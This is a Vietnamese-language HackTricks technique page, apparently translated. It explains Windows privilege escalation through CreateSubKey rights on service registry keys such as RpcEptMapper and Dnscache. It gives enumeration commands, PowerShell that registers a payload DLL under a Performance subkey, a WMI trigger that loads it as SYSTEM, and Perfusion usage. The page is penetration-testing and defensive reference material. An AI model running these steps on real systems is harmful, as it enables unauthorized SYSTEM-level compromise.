# <span class="translation-source-anchor" id="appenddataaddsubdirectory-permission-over-service-registry"></span>Quyền AppendData/AddSubdirectory trên Service Registry

{{#include ../../banners/hacktricks-training.md}}

**Bài đăng gốc ở** [**https://itm4n.github.io/windows-registry-rpceptmapper-eop/**](https://itm4n.github.io/windows-registry-rpceptmapper-eop/)<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="summary"></span>Tóm tắt

Nếu bạn chỉ có quyền **`Create Subkey`** / **`AppendData/AddSubdirectory`** trên khóa registry của dịch vụ, đây vẫn là một manh mối tốt để leo thang đặc quyền. Thông thường, bạn **không thể** ghi đè trực tiếp `ImagePath`, `ServiceDll` hoặc các giá trị hiện có khác, nhưng có thể bạn vẫn tạo được khóa con **`Performance`** bên dưới:

- **`HKLM\SYSTEM\CurrentControlSet\Services\RpcEptMapper`**
- **`HKLM\SYSTEM\CurrentControlSet\Services\Dnscache`**
- Bất kỳ khóa **`HKLM\SYSTEM\CurrentControlSet\Services\<service>`** nào khác mà token của bạn có quyền **`KEY_CREATE_SUB_KEY`**

Mẹo ở đây là Windows vẫn hỗ trợ mô hình đăng ký **PerfLib V1** cũ. Nếu dịch vụ có khóa con **`Performance`** , Windows có thể tải DLL từ đó khi một trình tiêu thụ bộ đếm hiệu năng yêu cầu dữ liệu.

Theo tài liệu của Microsoft, cấu hình đăng ký tối thiểu là:<sup>[[1]](#references)</sup>

```text
HKLM\SYSTEM\CurrentControlSet\Services\<service>\Performance
  Library = C:\Path\payload.dll
  Open    = OpenPerfData
  Collect = CollectPerfData
  Close   = ClosePerfData
```

Vì vậy, điểm mấu chốt về mặt khai thác là: **đừng bỏ qua phát hiện về registry của dịch vụ chỉ vì bạn chỉ có quyền `CreateSubKey` thay vì `SetValue`**.<sup>[[3]](#references)</sup>

## <span class="translation-source-anchor" id="why-this-is-enough-for-code-execution"></span>Vì sao như vậy là đủ để thực thi mã

Khóa con `Performance` thường **không** tồn tại theo mặc định trên các dịch vụ này, vì vậy **`KEY_CREATE_SUB_KEY`** chính là quyền cần thiết. Khi khóa đã tồn tại và có chứa `Library`/`Open`/`Collect`/`Close`, bất kỳ **trình tiêu thụ bộ đếm hiệu năng** nào cũng có thể kích hoạt việc tải DLL.<sup>[[3]](#references)</sup>

Một vài chi tiết quan trọng:

- Giá trị **`Library`** có thể trỏ đến **đường dẫn DLL đầy đủ**.
- DLL phải xuất các hàm **`OpenPerfData`**, **`CollectPerfData`** và **`ClosePerfData`** , đồng thời trả về `ERROR_SUCCESS`.
- Mã chạy trong **ngữ cảnh của trình tiêu thụ**, **không nhất thiết trong chính tiến trình dịch vụ dễ bị tấn công**.
- Trong trường hợp kinh điển `RpcEptMapper` / `Dnscache`, một **truy vấn hiệu năng WMI** có thể khiến **`wmiprvse.exe`** tải DLL với tư cách **`NT AUTHORITY\SYSTEM`**.

Đây là lý do dễ bỏ sót quyền này khi phân loại: khóa dịch vụ cha không "có thể ghi hoàn toàn", nhưng vẫn có thể bị lợi dụng.

## <span class="translation-source-anchor" id="quick-enumeration"></span>Liệt kê nhanh

Kiểm tra thủ công bằng **AccessChk**:

```bash
accesschk.exe -k -w hklm\system\currentcontrolset\services\rpceptmapper
accesschk.exe -k -w hklm\system\currentcontrolset\services\dnscache
```

Ví dụ PowerShell để tìm các principal có đặc quyền thấp được cấp **`CreateSubKey`** trên khóa dịch vụ:

```powershell
Get-ChildItem HKLM:\SYSTEM\CurrentControlSet\Services | ForEach-Object {
  $weak = (Get-Acl $_.PSPath).Access | Where-Object {
    $_.AccessControlType -eq 'Allow' -and
    ($_.RegistryRights -band [System.Security.AccessControl.RegistryRights]::CreateSubKey) -eq [System.Security.AccessControl.RegistryRights]::CreateSubKey -and
    $_.IdentityReference -match 'Users|Authenticated Users|INTERACTIVE|Network Configuration Operators'
  }
  if ($weak) {
    [pscustomobject]@{Service=$_.PSChildName; Principals=($weak.IdentityReference -join ', '); Rights=($weak.RegistryRights -join '; ')}
  }
}
```

Công cụ hữu ích:

- **PrivescCheck**: `Get-ModifiableRegistryPath` được tạo riêng để phát hiện dạng vấn đề này.<sup>[[3]](#references)</sup>
- **SharpUp**: `SharpUp.exe audit ModifiableServiceRegistryKeys`
- **Perfusion**: tự động hóa việc thả DLL, đăng ký `Performance`, kích hoạt WMI, sao chép token và dọn dẹp trên các mục tiêu cũ còn dễ bị tấn công (ví dụ: `Perfusion.exe -c cmd -i -k Dnscache`).<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="abuse-flow"></span>Quy trình khai thác

Tạo khóa con `Performance` và điền các giá trị cần thiết:<sup>[[3]](#references)</sup>

```powershell
$svc = 'RpcEptMapper' # or Dnscache / NetBT / another vulnerable service
$k = "HKLM:\SYSTEM\CurrentControlSet\Services\$svc\Performance"
New-Item $k -Force | Out-Null
New-ItemProperty $k -Name Library -Value "$pwd\payload.dll" -PropertyType String -Force | Out-Null
New-ItemProperty $k -Name Open -Value 'OpenPerfData' -PropertyType String -Force | Out-Null
New-ItemProperty $k -Name Collect -Value 'CollectPerfData' -PropertyType String -Force | Out-Null
New-ItemProperty $k -Name Close -Value 'ClosePerfData' -PropertyType String -Force | Out-Null
```

Sau đó kích hoạt một bộ tiêu thụ hiệu năng có **đặc quyền** . Một ví dụ kinh điển là truy vấn WMI trên các lớp `Win32_Perf*`:<sup>[[3]](#references)</sup>

```powershell
powershell.exe -NoProfile -Command "Get-WmiObject -List | Where-Object { $_.Name -like 'Win32_Perf*' } | Out-Null"
```

Ghi chú vận hành:

- Khởi chạy **`perfmon.exe`** hữu ích để xác minh rằng việc đăng ký bộ đếm là chính xác, nhưng thường việc này chỉ tải DLL trong **ngữ cảnh người dùng của bạn**.
- Để thực hiện LPE thực sự, hãy kích hoạt một bộ tiêu thụ có **đặc quyền** , chẳng hạn như **WMI**.
- Nếu tự viết exploit, việc khởi chạy trực tiếp `cmd.exe` từ bên trong DLL thường khiến bạn có một shell trong **phiên 0**. `Perfusion` khắc phục điều này bằng cách sao chép token có đặc quyền vào một tiến trình được tạo ở trạng thái tạm dừng trong phiên của kẻ tấn công.<sup>[[4]](#references)</sup>
- Khớp kiến trúc DLL với bộ tiêu thụ mục tiêu (**x64 trên hệ thống x64**).

## <span class="translation-source-anchor" id="version-notes--recent-developments"></span>Ghi chú về phiên bản / diễn biến gần đây

Trong lịch sử, các khóa yếu có sẵn là:<sup>[[4]](#references)</sup>

- **Windows 7 / Windows Server 2008 R2**: `RpcEptMapper` và `Dnscache`
- **Windows 8 / Máy chủ Windows 2012**: `RpcEptMapper`

`Perfusion` ghi nhận rằng các bản cập nhật **tháng 4 năm 2021** đã loại bỏ con đường khai thác dễ dàng trên **Windows 8 / Windows Server 2012** đã cập nhật, trong khi **Windows 7 / Windows Server 2008 R2** vẫn có thể bị khai thác thông qua **`Dnscache`**.<sup>[[4]](#references)</sup>

Thủ thuật này **không chỉ thuộc về quá khứ**. Vào **tháng 1 năm 2025**, Microsoft đã vá một sự cố AD DS liên quan, trong đó các thành viên của **`Network Configuration Operators`** có thể tạo khóa con bên dưới **`Dnscache`** và **`NetBT`**, và có thể tái sử dụng ý tưởng **đăng ký DLL bộ đếm hiệu năng** tương tự để đạt được quyền **SYSTEM** trên các hệ thống được hỗ trợ.<sup>[[2]](#references)</sup>

Vì vậy, bài học hiện nay mang tính tổng quát: bất cứ khi nào một principal có ít đặc quyền có **`CreateSubKey`** trên **`HKLM\SYSTEM\CurrentControlSet\Services\<service>`**, hãy kiểm tra xem liệu chỉ cần khóa con **`Performance`** đã đủ hay chưa trước khi bỏ qua phát hiện đó.

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Microsoft Learn - Tạo khóa Performance của ứng dụng](https://learn.microsoft.com/en-us/windows/win32/perfctrs/creating-the-applications-performance-key)
- [2] [BirkeP - Lỗ hổng nâng cao đặc quyền trong Active Directory Domain Services (CVE-2025-21293)](https://birkep.github.io/posts/Windows-LPE/)
- [3] [itm4n - Quyền registry không an toàn của dịch vụ Windows RpcEptMapper dẫn đến EoP](https://itm4n.github.io/windows-registry-rpceptmapper-eop/)
- [4] [itm4n - Perfusion (exploit cho lỗ hổng quyền trên khóa registry RpcEptMapper)](https://github.com/itm4n/Perfusion)

{{#include ../../banners/hacktricks-training.md}}
